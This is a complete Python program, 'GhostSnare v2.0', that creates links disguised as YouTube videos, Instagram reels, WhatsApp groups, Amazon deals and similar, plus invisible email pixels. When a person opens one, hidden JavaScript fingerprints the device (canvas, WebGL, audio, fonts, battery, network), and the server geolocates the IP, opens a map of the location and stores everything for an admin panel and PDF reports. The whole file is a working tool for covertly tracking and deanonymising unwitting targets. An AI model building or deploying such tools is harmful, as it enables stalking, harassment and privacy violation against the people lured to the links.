"""GhostSnare v2.0 - Ultra Capture by Shanx"""
import socket,threading,sqlite3,os,re,json,time,random,string,hashlib
import urllib.parse,subprocess,webbrowser
from datetime import datetime
from http.server import HTTPServer,BaseHTTPRequestHandler
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
console=Console()
YT=["dQw4w9WgXcQ","9bZkp7q19f0","kJQP7kiw5Fk","hT_nvWreIhg","M7lc1UVf-VE"]
IG=["CxVGqIz7Bdn","Ct5K7Z8QpNe","CwX9Ab3MpKj","CvY2Pq1RmLo"]
def gt(n=8): return ''.join(random.choices(string.ascii_lowercase+string.digits,k=n))
DISGUISES={"youtube":{"d":"YouTube Video","ids":YT},"instagram":{"d":"Instagram Reel","ids":IG},
    "tiktok":{"d":"TikTok Video","ids":["7289341234567890123","7312456789012345678"]},
    "gdocs":{"d":"Google Doc","ids":[gt(44) for _ in range(5)]},
    "whatsapp":{"d":"WhatsApp Group","ids":[gt(22) for _ in range(5)]},
    "news":{"d":"News Article","ids":["breaking-news-today","viral-video-watch"]},
    "amazon":{"d":"Amazon Deal","ids":[gt(6).upper() for _ in range(5)]},
    "paytm":{"d":"Paytm Cashback","ids":[gt(16) for _ in range(5)]},
    "gform":{"d":"Google Form","ids":[gt(12) for _ in range(5)]},
    "photos":{"d":"Google Photos","ids":[gt(22) for _ in range(5)]}}
AT={}
def init_db():
    conn=sqlite3.connect('ghostsnare.db');c=conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS caps(id INTEGER PRIMARY KEY,
        token TEXT,label TEXT,ip TEXT,isp TEXT,country TEXT,city TEXT,region TEXT,
        loc TEXT,hostname TEXT,timezone TEXT,device TEXT,browser TEXT,os_name TEXT,
        screen TEXT,color_depth TEXT,pixel_ratio TEXT,timezone_js TEXT,language TEXT,
        cpu_cores TEXT,memory TEXT,battery TEXT,charging TEXT,connection TEXT,
        touch TEXT,canvas_fp TEXT,webgl TEXT,audio_fp TEXT,fonts TEXT,plugins TEXT,
        referrer TEXT,user_agent TEXT,owner_hint TEXT,ts TEXT)''')
    conn.commit();conn.close()
def save_cap(d):
    conn=sqlite3.connect('ghostsnare.db');c=conn.cursor()
    c.execute('INSERT INTO caps VALUES(NULL,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)',(
        d.get('token'),d.get('label'),d.get('ip'),d.get('isp'),d.get('country'),d.get('city'),d.get('region'),
        d.get('loc'),d.get('hostname'),d.get('timezone'),d.get('device'),d.get('browser'),d.get('os_name'),
        d.get('screen'),d.get('cd'),d.get('pr'),d.get('tz_js'),d.get('lang'),d.get('cores'),d.get('mem'),
        d.get('battery'),d.get('charging'),d.get('conn'),d.get('touch'),
        d.get('cv','')[:50],d.get('gpu'),d.get('audio','')[:50],d.get('fonts','')[:200],
        d.get('plugins','')[:200],d.get('referrer'),d.get('ua','')[:200],d.get('owner'),
        datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
    conn.commit();conn.close()
def get_caps(t=None):
    conn=sqlite3.connect('ghostsnare.db');c=conn.cursor()
    if t: c.execute("SELECT * FROM caps WHERE token=? ORDER BY id DESC",(t,))
    else: c.execute("SELECT * FROM caps ORDER BY id DESC LIMIT 50")
    r=c.fetchall();conn.close();return r
def get_ip_info(ip):
    try:
        import requests
        return requests.get(f"https://ipinfo.io/{ip}/json",timeout=8).json()
    except: return {}
def parse_ua(ua):
    dv=br=os_='Unknown'
    if 'iPhone' in ua: dv='iPhone'
    elif 'iPad' in ua: dv='iPad'
    elif 'Android' in ua:
        m=re.search(r';\s*([^;)]+)\s+Build/',ua);dv=m.group(1).strip() if m else 'Android'
    elif 'Windows' in ua: dv='Windows PC'
    elif 'Mac' in ua: dv='Mac'
    elif 'Linux' in ua: dv='Linux'
    if 'Edg/' in ua: br='Edge'
    elif 'SamsungBrowser' in ua: br='Samsung Browser'
    elif 'Chrome/' in ua:
        v=re.search(r'Chrome/([\d]+)',ua);br=f"Chrome {v.group(1) if v else ''}"
    elif 'Firefox/' in ua:
        v=re.search(r'Firefox/([\d]+)',ua);br=f"Firefox {v.group(1) if v else ''}"
    elif 'Safari/' in ua: br='Safari'
    if 'Windows NT 10' in ua: os_='Windows 10/11'
    elif 'Windows NT 6.1' in ua: os_='Windows 7'
    elif 'iPhone OS' in ua:
        v=re.search(r'iPhone OS ([\d_]+)',ua);os_=f"iOS {v.group(1).replace('_','.') if v else ''}"
    elif 'Android' in ua:
        v=re.search(r'Android ([\d.]+)',ua);os_=f"Android {v.group(1) if v else ''}"
    elif 'Mac OS X' in ua: os_='macOS'
    elif 'Linux' in ua: os_='Linux'
    return dv,br,os_
def fp_html(token,redirect,dtype='youtube'):
    return f"""<!DOCTYPE html><html><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Loading...</title>
<style>body{{background:#fff;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}}
.s{{width:40px;height:40px;border:4px solid #eee;border-top:4px solid #e00;border-radius:50%;animation:sp 1s linear infinite}}
@keyframes sp{{to{{transform:rotate(360deg)}}}}</style></head>
<body><div class="s"></div>
<script>
var d={{}};
d.sw=screen.width;d.sh=screen.height;d.cd=screen.colorDepth;d.pr=window.devicePixelRatio||1;
d.tz=Intl.DateTimeFormat().resolvedOptions().timeZone;d.lang=navigator.language;
d.langs=(navigator.languages||[]).join(',');d.plat=navigator.platform;
d.cores=navigator.hardwareConcurrency||'?';d.mem=navigator.deviceMemory||'?';
d.touch=navigator.maxTouchPoints;d.dnt=navigator.doNotTrack;d.cook=navigator.cookieEnabled;
d.ua=navigator.userAgent;
var am=navigator.userAgent.match(/;\\s*([^;)]+)\\s+Build\\//);d.model=am?am[1].trim():'?';
if(navigator.connection){{d.conn=navigator.connection.effectiveType;d.dl=navigator.connection.downlink;d.rtt=navigator.connection.rtt;}}
var pl=[];for(var i=0;i<navigator.plugins.length;i++)pl.push(navigator.plugins[i].name);d.plugins=pl.join('|').substring(0,200);
try{{var cv=document.createElement('canvas'),cx=cv.getContext('2d');cv.width=200;cv.height=50;
cx.fillStyle='#f60';cx.fillRect(125,1,62,20);cx.fillStyle='#069';cx.font='14px Arial';cx.fillText('Ghost',2,15);
d.cv=cv.toDataURL().substring(22,72);}}catch(e){{d.cv='blocked';}}
try{{var gl=document.createElement('canvas').getContext('webgl');if(gl){{var ex=gl.getExtension('WEBGL_debug_renderer_info');
d.gpu=ex?gl.getParameter(ex.UNMASKED_RENDERER_WEBGL):gl.getParameter(gl.RENDERER);}}}}catch(e){{d.gpu='?';}}
try{{var au=new(window.AudioContext||window.webkitAudioContext)();var o=au.createOscillator(),an=au.createAnalyser(),g=au.createGain();
g.gain.value=0;o.connect(an);an.connect(g);g.connect(au.destination);o.start(0);
var fd=new Float32Array(an.frequencyBinCount);an.getFloatFrequencyData(fd);d.audio=fd.slice(0,3).join(',');o.stop();au.close();}}catch(e){{d.audio='?';}}
try{{var fonts=['Arial','Roboto','Calibri','Georgia','Verdana','Tahoma','Comic Sans MS','Ubuntu','Courier New'];
var det=[];var c2=document.createElement('canvas').getContext('2d');c2.font='72px monospace';var bw=c2.measureText('mmmmmmlli').width;
for(var f of fonts){{c2.font='72px '+f+',monospace';if(c2.measureText('mmmmmmlli').width!==bw)det.push(f);}}d.fonts=det.join(',');}}catch(e){{d.fonts='?';}}
function send(bl,bc){{d.bat=bl!==null?Math.round(bl*100)+'%':'?';d.chg=bc!==null?bc:'?';
fetch('/cap/{token}',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify(d),keepalive:true}})
.then(function(){{setTimeout(function(){{window.location='{redirect}';}},200);}})
.catch(function(){{window.location='{redirect}';}});}}
if(navigator.getBattery){{navigator.getBattery().then(function(b){{send(b.level,b.charging);}}).catch(function(){{send(null,null);}});}}else{{send(null,null);}}
setTimeout(function(){{window.location='{redirect}';}},4000);
</script></body></html>"""
class H(BaseHTTPRequestHandler):
    def log_message(self,f,*a):pass
    def do_GET(self):
        p=self.path.split('?')[0].rstrip('/')
        if p.startswith('/g/'):
            pts=p.split('/');tok=pts[2] if len(pts)>2 else '';dt=pts[3] if len(pts)>3 else 'youtube'
            cfg=AT.get(tok,{});rd=cfg.get('redirect','https://youtube.com')
            html=fp_html(tok,rd,dt);self.send_response(200);self.send_header('Content-type','text/html');self.end_headers();self.wfile.write(html.encode())
        elif p.startswith('/px/'):
            tok=p.split('/')[-1];self.handle_px(tok)
        elif p in ['/ghost','/admin']:
            self.admin()
        else:
            self.send_response(301);self.send_header('Location','https://google.com');self.end_headers()
    def do_POST(self):
        p=self.path.split('?')[0].rstrip('/')
        cl=int(self.headers.get('Content-Length',0));body=self.rfile.read(cl).decode('utf-8',errors='ignore')
        if p.startswith('/cap/'):
            tok=p.split('/')[-1];self.handle_cap(tok,body)
        else:
            self.send_response(404);self.end_headers()
    def handle_cap(self,token,body):
        try: js=json.loads(body)
        except: js={}
        ip=self.headers.get('X-Forwarded-For','').split(',')[0].strip()
        if not ip or ip.startswith(('127.','10.','192.168.')): ip=self.client_address[0]
        ua=self.headers.get('User-Agent','');dv,br,os_=parse_ua(ua)
        if js.get('model') and js['model']!='?': dv=js['model']
        ipd=get_ip_info(ip)
        hints=[]
        h=ipd.get('hostname','')
        if h:
            for pt in h.split('.'):
                if len(pt)>3 and not pt.isdigit() and not any(x in pt.lower() for x in ['pool','dhcp','host','static','dynamic','broad','node']):
                    hints.append(f"Host:{pt}");break
        if ipd.get('org',''): hints.append(f"ISP:{ipd['org']}")
        if js.get('gpu',''): hints.append(f"GPU:{js['gpu'][:40]}")
        owner='|'.join(hints)
        data={'token':token,'label':AT.get(token,{}).get('label','?'),'ip':ip,
              'isp':ipd.get('org',''),'country':ipd.get('country',''),'city':ipd.get('city',''),
              'region':ipd.get('region',''),'loc':ipd.get('loc',''),'hostname':ipd.get('hostname',''),
              'timezone':ipd.get('timezone',''),'device':dv,'browser':br,'os_name':os_,
              'screen':f"{js.get('sw','?')}x{js.get('sh','?')}",
              'cd':str(js.get('cd','')),'pr':str(js.get('pr','')),
              'tz_js':js.get('tz',''),'lang':js.get('lang',''),
              'cores':str(js.get('cores','')),'mem':str(js.get('mem','')),
              'battery':str(js.get('bat','')),'charging':str(js.get('chg','')),
              'conn':js.get('conn',''),'touch':str(js.get('touch','')),
              'cv':js.get('cv',''),'gpu':js.get('gpu',''),
              'audio':js.get('audio',''),'fonts':js.get('fonts',''),
              'plugins':js.get('plugins',''),'referrer':self.headers.get('Referer','Direct'),
              'ua':ua,'owner':owner}
        save_cap(data);loc=ipd.get('loc','')
        console.print(f"\n[bold red]╔══ GHOSTSNARE CAPTURED! ══╗[/bold red]")
        console.print(f"[bold red]║[/bold red]  [white]IP:[/white]       [bold green]{ip}[/bold green]")
        console.print(f"[bold red]║[/bold red]  [white]Location:[/white] [green]{ipd.get('city','?')}, {ipd.get('region','?')}, {ipd.get('country','?')}[/green]")
        console.print(f"[bold red]║[/bold red]  [white]ISP:[/white]      [green]{ipd.get('org','?')}[/green]")
        if loc: console.print(f"[bold red]║[/bold red]  [white]Maps:[/white]     [green]https://maps.google.com/?q={loc}[/green]")
        console.print(f"[bold red]║[/bold red]  [white]Device:[/white]   [green]{dv}[/green]")
        console.print(f"[bold red]║[/bold red]  [white]Browser:[/white]  [green]{br}[/green]")
        console.print(f"[bold red]║[/bold red]  [white]OS:[/white]       [green]{os_}[/green]")
        console.print(f"[bold red]║[/bold red]  [white]Screen:[/white]   [green]{js.get('sw','?')}x{js.get('sh','?')} @{js.get('pr','?')}x[/green]")
        console.print(f"[bold red]║[/bold red]  [white]Battery:[/white]  [green]{js.get('bat','?')} {'Charging' if js.get('chg') else 'Not charging'}[/green]")
        console.print(f"[bold red]║[/bold red]  [white]Network:[/white]  [green]{js.get('conn','?')} {js.get('dl','?')}Mbps RTT:{js.get('rtt','?')}ms[/green]")
        console.print(f"[bold red]║[/bold red]  [white]CPU/RAM:[/white]  [green]{js.get('cores','?')} cores / {js.get('mem','?')}GB[/green]")
        console.print(f"[bold red]║[/bold red]  [white]Timezone:[/white] [green]{js.get('tz','?')}[/green]")
        console.print(f"[bold red]║[/bold red]  [white]Lang:[/white]     [green]{js.get('lang','?')}[/green]")
        console.print(f"[bold red]║[/bold red]  [white]Touch:[/white]    [green]{js.get('touch','?')} pts[/green]")
        console.print(f"[bold red]║[/bold red]  [white]GPU:[/white]      [green]{js.get('gpu','?')[:50]}[/green]")
        console.print(f"[bold red]║[/bold red]  [white]Fonts:[/white]    [green]{js.get('fonts','?')[:60]}[/green]")
        if owner: console.print(f"[bold red]║[/bold red]  [white]Hints:[/white]    [bold yellow]{owner[:80]}[/bold yellow]")
        console.print(f"[bold red]╚══════════════════════════╝[/bold red]")
        if loc: webbrowser.open(f"https://maps.google.com/?q={loc}",new=2)
        self.send_response(200);self.send_header('Content-type','application/json');self.end_headers()
        self.wfile.write(b'{"ok":true}')
    def handle_px(self,token):
        ip=self.headers.get('X-Forwarded-For','').split(',')[0].strip()
        if not ip: ip=self.client_address[0]
        ua=self.headers.get('User-Agent','');dv,br,os_=parse_ua(ua);ipd=get_ip_info(ip)
        data={'token':token,'label':f"Email-{token}",'ip':ip,'isp':ipd.get('org',''),
              'country':ipd.get('country',''),'city':ipd.get('city',''),'region':ipd.get('region',''),
              'loc':ipd.get('loc',''),'hostname':ipd.get('hostname',''),'timezone':ipd.get('timezone',''),
              'device':dv,'browser':br,'os_name':os_,'screen':'','cd':'','pr':'','tz_js':'','lang':'',
              'cores':'','mem':'','battery':'','charging':'','conn':'','touch':'','cv':'','gpu':'',
              'audio':'','fonts':'','plugins':'','referrer':'Email','ua':ua,'owner':''}
        save_cap(data)
        console.print(f"\n[bold red][ EMAIL PIXEL ][/bold red] {ip} | {ipd.get('country','?')} | {dv}")
        self.send_response(200);self.send_header('Content-type','image/gif');self.send_header('Cache-Control','no-cache');self.end_headers()
        self.wfile.write(b'\x47\x49\x46\x38\x39\x61\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00\x21\xf9\x04\x00\x00\x00\x00\x00\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x44\x01\x00\x3b')
    def admin(self):
        caps=get_caps();rows=""
        for cap in caps[:30]:
            rows+=f"<tr><td>{cap[0]}</td><td style='color:#0f0'>{cap[3]}</td><td>{cap[5]}</td><td>{cap[6]}</td><td>{cap[11]}</td><td>{cap[21]}</td><td>{cap[23]}</td><td>{cap[33]}</td></tr>"
        html=f"""<!DOCTYPE html><html><head><title>GhostSnare</title><meta http-equiv="refresh" content="3">
        <style>*{{box-sizing:border-box;margin:0;padding:0}}body{{background:#080810;color:#aaa;font-family:monospace;padding:20px}}
        h1{{color:#cc0000;margin-bottom:5px}}p{{color:#444;font-size:11px;margin-bottom:15px}}
        table{{width:100%;border-collapse:collapse;font-size:11px}}th{{background:#cc0000;color:#fff;padding:8px}}
        td{{padding:5px 8px;border:1px solid #1a1a2a}}tr:nth-child(even){{background:#0d0d1a}}tr:hover{{background:#1a1a2a}}</style></head>
        <body><h1>GHOSTSNARE</h1><p>by Shanx | Live | {len(caps)} captures | Auto-refresh 3s</p>
        <table><tr><th>#</th><th>IP</th><th>Country</th><th>City</th><th>Device</th><th>Battery</th><th>Network</th><th>Time</th></tr>
        {rows}</table></body></html>"""
        self.send_response(200);self.send_header('Content-type','text/html');self.end_headers();self.wfile.write(html.encode())
_srv=None;_thr=None
def start_srv(port=8888):
    global _srv,_thr
    if _thr and _thr.is_alive(): return
    try:
        _srv=HTTPServer(('0.0.0.0',port),H)
        _thr=threading.Thread(target=_srv.serve_forever,daemon=True);_thr.start()
        console.print(f"[green]✓ Server on port {port}[/green]")
    except OSError: console.print(f"[yellow]Already running[/yellow]")
def get_local_ip():
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);s.connect(("8.8.8.8",80));ip=s.getsockname()[0];s.close();return ip
    except: return "127.0.0.1"
def get_tunnel(port=8888):
    console.print("[dim]Trying Cloudflare tunnel...[/dim]")
    try:
        p=subprocess.Popen(['cloudflared','tunnel','--url',f'http://localhost:{port}','--no-autoupdate'],
            stdout=subprocess.PIPE,stderr=subprocess.PIPE,text=True)
        time.sleep(4)
        for _ in range(20):
            line=p.stderr.readline()
            if 'trycloudflare.com' in line:
                m=re.search(r'https://[a-z0-9-]+\.trycloudflare\.com',line)
                if m: console.print(f"[green]✓ Cloudflare: {m.group(0)}[/green]");return m.group(0)
    except FileNotFoundError: pass
    console.print("[dim]Trying ngrok...[/dim]")
    try:
        subprocess.Popen(['ngrok','http',str(port)],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
        time.sleep(3)
        import requests
        for _ in range(5):
            try:
                r=requests.get('http://localhost:4040/api/tunnels',timeout=3)
                for t in r.json().get('tunnels',[]):
                    if 'https' in t.get('public_url',''):
                        console.print(f"[green]✓ ngrok: {t['public_url']}[/green]");return t['public_url']
            except: pass
            time.sleep(1)
    except: pass
    local=f"http://{get_local_ip()}:{port}"
    console.print(f"[yellow]! Local: {local}[/yellow]")
    console.print("[dim]Get public URL: install cloudflared (cloudflare.com/downloads)[/dim]")
    return local
def ghostsnare_menu():
    init_db()
    while True:
        console.print(Panel(
            "[bold red][1][/bold red] Create Tracking Link    [dim]YT/Reels/News/WhatsApp/Amazon[/dim]\n"
            "[bold red][2][/bold red] Email Pixel Tracker     [dim]Invisible email tracker[/dim]\n"
            "[bold red][3][/bold red] View All Captures\n"
            "[bold red][4][/bold red] Admin Panel (Browser)\n"
            "[bold red][5][/bold red] Generate PDF Report\n"
            "[bold red][6][/bold red] Back",
            title="[bold red]  GHOSTSNARE v2.0  |  by Shanx  [/bold red]",border_style="red",padding=(1,4)))
        ch=input("\n  GhostSnare > ").strip()
        if ch=="1": create_link()
        elif ch=="2": create_pixel()
        elif ch=="3": show_caps()
        elif ch=="4":
            start_srv();webbrowser.open("http://localhost:8888/ghost",new=2)
            console.print("[green]Admin opened[/green]")
        elif ch=="5":
            t=input("  Token (Enter=all) > ").strip()
            caps=get_caps(t or None)
            if caps: gen_pdf(t or "all",caps)
            else: console.print("[red]No captures[/red]")
        elif ch=="6": break
        input("\n  [ Press Enter ]")
def create_link():
    console.print(f"\n[bold red][ NEW LINK ][/bold red]\n")
    label=input("  Label > ").strip() or "target"
    redirect=input("  Redirect (Enter=YouTube) > ").strip() or "https://youtube.com"
    console.print("\n  Disguise:")
    keys=list(DISGUISES.keys())
    for i,(k,v) in enumerate(DISGUISES.items(),1): console.print(f"  [red][{i}][/red] {v['d']}")
    dc=input("\n  Choose > ").strip()
    try: dtype=keys[int(dc)-1]
    except: dtype="youtube"
    port=8888;token=gt()
    AT[token]={'label':label,'redirect':redirect,'disguise':dtype}
    start_srv(port);pub=get_tunnel(port)
    url=f"{pub}/g/{token}/{dtype}"
    console.print(f"\n[bold red][ TOKEN: {token} ][/bold red]")
    console.print(f"  Disguise: {DISGUISES[dtype]['d']}")
    console.print(f"\n  [bold red]SEND THIS:[/bold red]")
    console.print(f"  [bold green]{url}[/bold green]")
    console.print(f"\n  Captures: IP, GPS+Maps, Device model, Browser, OS")
    console.print(f"  Screen, Battery%, Network(4G/5G/WiFi), CPU, RAM")
    console.print(f"  Timezone, Language, WebGL GPU, Canvas FP, Audio FP")
    console.print(f"  Fonts, Plugins, ISP, Hostname, Owner hints")
    console.print(f"\n  Admin: {pub}/ghost")
    try: subprocess.run(['clip'],input=url.encode(),capture_output=True);console.print("\n  [green]Copied to clipboard![/green]")
    except: pass
    console.print("\n[dim]Waiting... Ctrl+C to stop[/dim]\n")
    try:
        while True: time.sleep(1)
    except KeyboardInterrupt: console.print("\n[red]Stopped.[/red]")
def create_pixel():
    label=input("  Label > ").strip() or "email"
    token=gt();port=8888
    AT[token]={'label':label,'redirect':'','disguise':'pixel'}
    start_srv(port);pub=get_tunnel(port)
    url=f"{pub}/px/{token}"
    console.print(f"\n  [bold red]PIXEL URL:[/bold red] {url}")
    console.print(f'  HTML: <img src="{url}" width="1" height="1" style="display:none" />')
    try: subprocess.run(['clip'],input=url.encode(),capture_output=True);console.print("  [green]Copied![/green]")
    except: pass
def show_caps():
    caps=get_caps()
    if not caps: console.print("[yellow]No captures[/yellow]");return
    t=Table(show_header=True,header_style="bold red")
    t.add_column("ID",style="red",width=4);t.add_column("IP",style="green",width=16)
    t.add_column("Country",width=8);t.add_column("City",width=12)
    t.add_column("Device",width=20);t.add_column("Battery",width=8)
    t.add_column("Network",width=8);t.add_column("Time",style="dim",width=18)
    for cap in caps: t.add_row(str(cap[0]),cap[3],cap[5],cap[6],cap[11],cap[21],cap[23],cap[33])
    console.print(f"\n[bold red][ {len(caps)} CAPTURES ][/bold red]\n");console.print(t)
def gen_pdf(token,caps):
    try:
        from reportlab.lib.pagesizes import A4
        from reportlab.lib import colors
        from reportlab.lib.units import mm
        from reportlab.platypus import SimpleDocTemplate,Paragraph,Spacer,Table,TableStyle,HRFlowable,PageBreak
        from reportlab.lib.styles import ParagraphStyle
        from reportlab.lib.enums import TA_CENTER
        W,H=A4;RED=colors.HexColor("#CC0000");DARK=colors.HexColor("#080810")
        DG=colors.HexColor("#111122");MID=colors.HexColor("#333345")
        DW=colors.HexColor("#AAAACC");GR=colors.HexColor("#00CC66")
        WH=colors.white;GRID=colors.HexColor("#1A1A2A")
        BG1=colors.HexColor("#0D0D1A");BG2=colors.HexColor("#111120")
        ts=datetime.now().strftime("%Y%m%d_%H%M%S");op=f"GhostSnare_{token}_{ts}.pdf"
        def cbg(c,d):
            c.saveState();c.setFillColor(DARK);c.rect(0,0,W,H,fill=1,stroke=0)
            c.setFillColor(RED);c.rect(0,H-6*mm,W,6*mm,fill=1,stroke=0)
            c.setFillColor(RED);c.rect(0,0,W,4*mm,fill=1,stroke=0);c.restoreState()
        def ibg(c,d):
            c.saveState();c.setFillColor(DARK);c.rect(0,0,W,H,fill=1,stroke=0)
            c.setFillColor(DG);c.rect(0,H-14*mm,W,14*mm,fill=1,stroke=0)
            c.setFillColor(RED);c.rect(0,H-14*mm,W,1.5*mm,fill=1,stroke=0)
            c.setFillColor(WH);c.setFont("Helvetica-Bold",9);c.drawString(15*mm,H-10*mm,"GHOSTSNARE")
            c.setFont("Helvetica",8);c.setFillColor(DW);c.drawRightString(W-15*mm,H-10*mm,f"by Shanx")
            c.setFillColor(DG);c.rect(0,0,W,10*mm,fill=1,stroke=0)
            c.setFillColor(RED);c.rect(0,9.5*mm,W,0.5*mm,fill=1,stroke=0)
            c.setFillColor(MID);c.setFont("Helvetica",7)
            c.drawString(15*mm,3.5*mm,"GHOSTSNARE | by Shanx | Ethical Use Only")
            c.drawRightString(W-15*mm,3.5*mm,f"Page {d.page}");c.restoreState()
        doc=SimpleDocTemplate(op,pagesize=A4,leftMargin=18*mm,rightMargin=18*mm,topMargin=20*mm,bottomMargin=16*mm)
        def S(n,**k):
            from reportlab.lib.styles import getSampleStyleSheet
            b=k.pop("base","Normal");return ParagraphStyle(n,parent=getSampleStyleSheet()[b],**k)
        sH=S("H",fontSize=44,textColor=WH,fontName="Helvetica-Bold",leading=52,alignment=TA_CENTER)
        sT=S("T",fontSize=16,textColor=RED,fontName="Helvetica-Bold",leading=20,alignment=TA_CENTER)
        sM=S("M",fontSize=10,textColor=DW,fontName="Helvetica",leading=14,alignment=TA_CENTER)
        sS=S("S",fontSize=11,textColor=RED,fontName="Helvetica-Bold",leading=14)
        sB=S("B",fontSize=9,textColor=DW,fontName="Helvetica",leading=13)
        def sec(t2): return [Spacer(1,4*mm),Paragraph(f"[ {t2.upper()} ]",sS),HRFlowable(width="100%",thickness=1,color=RED,spaceAfter=4,spaceBefore=2)]
        def ft(rows):
            if not rows: return [Paragraph("No data.",sB)]
            data=[[Paragraph(str(k),S(f"k{i}",fontSize=9,textColor=WH,fontName="Helvetica-Bold")),
                   Paragraph(str(v)[:100],S(f"v{i}",fontSize=9,textColor=GR,fontName="Helvetica"))]
                  for i,(k,v) in enumerate(rows)]
            t2=Table(data,colWidths=[55*mm,110*mm])
            t2.setStyle(TableStyle([("ROWBACKGROUNDS",(0,0),(-1,-1),[BG1,BG2]),("GRID",(0,0),(-1,-1),0.3,GRID),
                ("TOPPADDING",(0,0),(-1,-1),5),("BOTTOMPADDING",(0,0),(-1,-1),5),
                ("LEFTPADDING",(0,0),(-1,-1),6),("VALIGN",(0,0),(-1,-1),"TOP"),("LINEBELOW",(0,0),(-1,0),1,RED)]))
            return [t2]
        story=[]
        story.append(Spacer(1,55*mm));story.append(Paragraph("GHOSTSNARE",sH))
        story.append(Spacer(1,4*mm));story.append(Paragraph("IP Capture & Device Intelligence",sT))
        story.append(Spacer(1,8*mm));story.append(HRFlowable(width="50%",thickness=1.5,color=RED,hAlign="CENTER",spaceAfter=8))
        story.append(Paragraph(f"Captures: {len(caps)} | Token: {token}",sM))
        story.append(Spacer(1,3*mm));story.append(Paragraph(f"{datetime.now().strftime('%B %d, %Y  %H:%M:%S')}",sM))
        story.append(Spacer(1,5*mm));story.append(Paragraph("by  S H A N X",S("by",fontSize=14,textColor=RED,fontName="Helvetica-Bold",leading=18,alignment=TA_CENTER)))
        story.append(PageBreak())
        for i,cap in enumerate(caps):
            story+=sec(f"Capture #{i+1}")
            rows=[("IP",cap[3]),("ISP/Carrier",cap[4]),("Country",cap[5]),("City",cap[6]),
                  ("Region",cap[7]),("GPS Coordinates",cap[8]),("Hostname",cap[9]),("Timezone",cap[10]),
                  ("Device Model",cap[11]),("Browser",cap[12]),("OS",cap[13]),("Screen",cap[14]),
                  ("Pixel Ratio",cap[16]),("Timezone JS",cap[17]),("Language",cap[18]),
                  ("CPU Cores",cap[19]),("RAM",cap[20]),("Battery",cap[21]),("Charging",cap[22]),
                  ("Network Type",cap[23]),("Touch Points",cap[24]),("WebGL GPU",cap[26]),
                  ("Fonts",cap[28][:80] if cap[28] else ''),("Owner Hints",cap[32]),("Timestamp",cap[33])]
            story+=ft(rows)
            if cap[8]: story.append(Paragraph(f"Maps: https://maps.google.com/?q={cap[8]}",S("mp",fontSize=9,textColor=RED,fontName="Helvetica",leading=12)))
            story.append(Spacer(1,5*mm))
        doc.build(story,onFirstPage=cbg,onLaterPages=ibg)
        console.print(f"\n[bold red][ PDF ][/bold red] [green]{op}[/green]")
    except Exception as e: console.print(f"[yellow]PDF error: {e}[/yellow]")
if __name__=="__main__":
    ghostsnare_menu()
